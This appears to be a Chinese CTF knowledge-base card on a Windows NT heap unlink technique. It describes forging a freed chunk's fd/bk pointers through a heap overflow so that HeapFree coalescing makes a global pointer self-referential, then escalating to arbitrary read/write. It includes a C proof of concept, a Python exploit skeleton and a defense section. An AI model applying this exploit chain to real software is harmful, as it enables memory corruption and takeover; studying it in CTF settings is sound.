---
id: binary-pwn-heap-windows-nt-heap-unlink-fd-bk-pointer-self
title: Windows NT 堆 unlink：堆溢出改写空闲块 fd/bk 触发 HeapFree 合并，让全局指针自指并升级为任意读写
type: scenario
domain: binary
path: binary/pwn/heap
technique: windows-nt-heap-unlink-fd-bk-global-pointer-self
tags:
- pwn
- heap
- windows
- nt-heap
- unlink
- fd-bk
- arbitrary-write
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:57:12+08:00'
  notes: 已对照原文核对（原文无图片）：polish 的 read_n 长度可控堆溢出、逐字节泄露空闲块加密头并恢复、destroy(4) 后溢出改写块 2 的 fd/bk 为 ptr_addr+4/ptr_addr+8、free 块 1 合并触发 HeapFree unlink、1337 后门置位 g_inuse 并经索引 2 控制索引 3 指针实现任意读写，均与原文一致；C 最小验证示例与原文相同。核对中修正两处：利用步骤去掉误用的 Linux prev_size/PREV_INUSE 表述，改为按原文的加密块头保留+free 相邻块合并描述；Linux unlink 对比补充 FD->bk==P/BK->fd==P 校验。全链 IAT/PEB/TEB/栈 ROP 已由关联的已验证 Windows 堆卡覆盖，本卡聚焦 unlink 原语，dedup 理由成立。原文无组件版本标记（Windows 10 为题目环境），affected_versions 省略正确；卡内无比赛名。
url: /docs/binary/pwn/heap/binary-pwn-heap-windows-nt-heap-unlink-fd-bk-pointer-self/
draft: false
kb_aliases:
- Windows 堆 unlink
- Nt heap unlink
- HeapFree unlink
- 空闲块 fd bk 伪造
- 全局指针自指
- Windows 堆双向链表
---

## 一句话结论

Windows 10 的 Nt 堆在 `HeapFree` 合并相邻空闲块时会对空闲链表执行双向 unlink（`FD->bk = BK; BK->fd = FD`）；堆溢出改写已释放块的 `fd/bk` 为全局块指针数组项附近的地址后 free 相邻块，unlink 即可把全局指针改写成指向自身或可控位置，再配合「占用标志可被后门改写」用索引间接控制指针，把一次堆溢出升级为任意地址读写。

## 原理

- **Nt 堆空闲块结构**：Windows 10 用户态 Nt 堆的块头（`_HEAP_ENTRY`）包含 Size/PreviousSize/SmallTagIndex/Flags 等字段，前 8 字节用 `HEAP->Encoding` 异或加密；空闲块在块头之后还有 `fd`/`bk` 两个链表指针，`HeapFree` 合并时依据它们做双向链表摘除。
- **unlink 写操作**：合并路径对空闲块执行 `FD->bk = BK; BK->fd = FD`，其中 FD/BK 来自块内被攻击者控制的 `fd/bk`。若把某个已释放块的 `fd/bk` 改成 `&global_ptr - 1` 与 `&global_ptr`（按 32 位字段对齐调整），unlink 后该全局指针就会被写成指向自身或其附近，等价于 Linux 的 unsafe unlink 效果，但字段布局与触发路径不同。
- **最小验证**：`HeapAlloc` 6 个 0x18 块，`HeapFree(ptr[2]); HeapFree(ptr[4]);` 后把 `*(void**)ptr[2] = &ptr[2] - 1`、`*(void**)(ptr[2]+4) = &ptr[2]`，再 `HeapFree(ptr[1])` 触发合并，打印可见 `ptr[2]` 已指向自己。
- **升级为任意读写**：题目把块指针放在全局数组 `g_sword[]`、占用状态放在 `g_inuse[]`。溢出把空闲块 `fd/bk` 指向 `ptr_addr+4`/`ptr_addr+8` 后 free 相邻块，unlink 改写全局指针；再用后门功能（输入 1337）把 `g_inuse[2]` 置位，使 `polish(2, 4, p32(ptr_addr+12))` 把索引 2 的指针改为指向索引 3 的指针槽，此后写索引 2 即任意地址写、读索引 3 即任意地址读。
- **前置的堆头泄露**：溢出改写相邻块头前必须保留其加密头原样。原文用「多溢出 1 字节 + check 读回」逐字节泄露空闲块的加密头，恢复后再构造 unlink 载荷，否则 free 时堆头校验失败。
- **与 Linux unlink 的差异**：Linux glibc 的 `unlink` 宏执行 `FD->bk=BK; BK->fd=FD` 前会校验 `FD->bk==P && BK->fd==P`（伪造块需被全局指针引用才能通过），chunk 头布局为 prev_size/size/fd/bk；Windows Nt 堆块头字段更多且有 Encoding 异或与 SmallTagIndex cookie，`fd/bk` 在块头之后，且触发点是 `HeapFree` 的合并路径。

## 触发条件

- 32 位 Windows 10 用户态程序使用 Nt 堆，存在可覆盖已释放块 `fd/bk` 的堆溢出（长度用户可控、无上限）。
- 程序有全局块指针数组与占用标志，且存在能改写占用标志的后门/逻辑缺陷（本例输入 1337 置位 `g_inuse`）。
- 能泄露空闲块加密头（或已知 `HEAP->Encoding` 密钥），保证溢出后的块头通过 free 校验。
- 目标未启用 Segment Heap 等强化堆；DEP/ASLR 需在后续用 ROP/泄露绕过（不在本原语内）。

## 利用步骤

1. 逆向下发 `polish`：确认 `read_n(g_sword[idx], size)` 的 size 由用户输入且无上限。
2. 申请多个同尺寸块并释放其中一块；用「溢出 1 字节 + check 读回」逐字节泄露该空闲块的加密头，恢复原头。
3. 从与空闲块相邻的块（本例块 1）溢出，保留已释放块（块 2）的加密块头原样，把其后的 `fd/bk` 改写为 `ptr_addr+4`/`ptr_addr+8`（原文在改写前先释放块 4）。
4. free 块 1 与空闲的块 2 合并，HeapFree 对块 2 执行 unlink，全局指针数组被改写（自指/指向可控位置）。
5. 用后门把 `g_inuse` 对应位置位，再写索引 2 的指针槽，使索引 2 控制索引 3 的指针，得到任意读写。
6. 后续按目标环境接 IAT 泄露模块基址、PEB/TEB 泄栈、栈上 ROP（完整链见关联卡）。

## PoC

最小 unlink 验证（原文 C 示例，Windows Nt 堆）：

```c
char* ptr[0x10];
HANDLE heap = HeapCreate(HEAP_NO_SERIALIZE, 0x2000, 0x2000);
for (int i = 0; i < 6; i++) ptr[i] = HeapAlloc(heap, HEAP_NO_SERIALIZE, 0x18);
HeapFree(heap, HEAP_NO_SERIALIZE, ptr[2]);
HeapFree(heap, HEAP_NO_SERIALIZE, ptr[4]);
*(void**)(ptr[2])     = &ptr[2] - 1;
*(void**)(ptr[2] + 4) = &ptr[2];
HeapFree(heap, HEAP_NO_SERIALIZE, ptr[1]);   // 合并触发 unlink，ptr[2] 指向自己
```

题目利用骨架（32 位，偏移按目标二进制重算；未在本机复跑）：

```python
# 泄露空闲块加密头并恢复
hdr = b''
while len(hdr) < 8:
    n = len(hdr)
    polish(1, 0x58 + n, b'a' * (0x58 + n) + b'\n')
    check(1); sh.recvuntil(b'a' * (0x58 + n))
    hdr += sh.recvuntil(b'\r\n', drop=True) + b'\0'
polish(1, 0x60, b'a' * 0x58 + hdr[:8] + b'\n')

# Windows heap unlink
destroy(4)
polish(1, 0x58 + 8 + 8, b'b' * 0x58 + hdr[:8] + p32(ptr_addr + 4) + p32(ptr_addr + 8) + b'\n')
destroy(1)

# 后门置位 + 指针数组劫持 -> 任意读写
sh.sendlineafter(b'choice?\r\n', b'1337')
sh.sendlineafter(b'target?\r\n', str(g_inuse + 2))
polish(2, 4, p32(ptr_addr + 12) + b'\n')
```

## 变体与关联

- **同一目标的全链**：[[binary-pwn-heap-windows-heap-entry-xor-decrypt-peb-teb-stack-rop]]（同样异或解密堆头并经 PEB/TEB/栈 ROP，但任意读写用 ntdll `mov [rcx],rdx;ret` gadget，不是 HeapFree unlink；IAT 泄露、PEB+0x3000=TEB、StackBase 扫描等细节见该卡）。
- **Linux 对照**：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（glibc `FD->bk=BK;BK->fd=FD` 劫持 chunks 数组打 GOT）、[[binary-pwn-heap-glibc235-offby-null-unlink-chunks-array-stack-rop]]（高版本 unlink 完整性检查下的伪造）。
- **变体**：64 位 Windows 的 `_HEAP_ENTRY` 布局与指针宽度不同，需按 8 字节字段调整 `fd/bk` 偏移；启用 Segment Heap 时合并与校验路径不同，原语可能失效。
- **边界**：无法泄露加密头/Encoding、堆头 cookie 校验严格、没有可控的全局指针数组或占用标志后门时，本链不成立。

## 检测与防御

- **修复根因**：`read_n` 限制写入长度不超过块大小；free 后置空指针并校验索引状态；删除可改写 `g_inuse` 的后门逻辑；对全局指针数组做边界与状态校验。
- **加固**：启用 Segment Heap/CFG/CET；保持 ASLR/DEP；关键进程使用隔离堆；对堆块头做完整性校验。
- **检测**：空闲块 `fd/bk` 指向全局数组或自身；free 前后块头被异常改写；进程读取自身堆头/指针数组附近内存；出现 `corrupted heap` 类异常。
- **测试侧提醒**：本卡为授权环境的 Windows 堆利用原语，块头布局与偏移随系统版本变化，必须按目标重新确认。
